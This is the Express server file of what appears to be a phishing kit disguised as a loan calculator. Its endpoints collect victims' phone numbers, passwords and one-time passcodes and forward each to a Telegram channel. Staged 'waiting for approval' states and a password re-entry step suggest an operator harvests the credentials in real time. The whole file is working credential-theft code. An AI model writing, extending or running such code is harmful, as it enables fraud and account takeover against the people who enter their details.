// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const { sendApplicant, sendOTP, sendReenteredPassword } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const PORT = process.env.PORT || 10000;

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// 1. Start session (calculator data)
app.post('/api/start', (req, res) => {
  const { loanAmount, interestRate, months, monthlyPayment } = req.body;
  const session = db.createSession({ loanAmount, interestRate, months, monthlyPayment });
  res.json({ sessionId: session.id });
});

// 2. Submit phone + password
app.post('/api/submit-applicant', async (req, res) => {
  const { sessionId, phone, password } = req.body;
  const session = db.getSession(sessionId);
  if (!session) return res.status(400).json({ error: 'Invalid session' });

  db.updateSession(sessionId, { phone, password, stage: 'WAITING_APPROVAL' });
  await sendApplicant(sessionId, phone, password);
  res.json({ success: true });
});

// 3. Submit OTP (first time OR re-entry after wrong)
app.post('/api/submit-otp', async (req, res) => {
  const { sessionId, otp } = req.body;
  const session = db.getSession(sessionId);
  if (!session) return res.status(400).json({ error: 'Invalid session' });

  db.updateSession(sessionId, {
    otp,
    otpStatus: 'SUBMITTED',
    stage: 'WAITING_OTP_APPROVAL'
  });
  await sendOTP(sessionId, session.phone, otp);
  res.json({ success: true });
});

// 4. Re-enter password
app.post('/api/reenter-password', async (req, res) => {
  const { sessionId, password } = req.body;
  const session = db.getSession(sessionId);
  if (!session) return res.status(400).json({ error: 'Invalid session' });

  db.updateSession(sessionId, {
    password,
    stage: 'WAITING_OTP',
    otpStatus: 'PENDING'
  });
  await sendReenteredPassword(sessionId, session.phone, password);
  res.json({ success: true });
});

// 5. Polling status
app.get('/api/status/:sessionId', (req, res) => {
  const session = db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  const deposit = session.loanAmount * 0.1;
  res.json({
    stage: session.stage,
    otpStatus: session.otpStatus,
    loanAmount: session.loanAmount,
    interestRate: session.interestRate,
    months: session.months,
    monthlyPayment: session.monthlyPayment,
    deposit: deposit
  });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running at http://localhost:${PORT}`);
});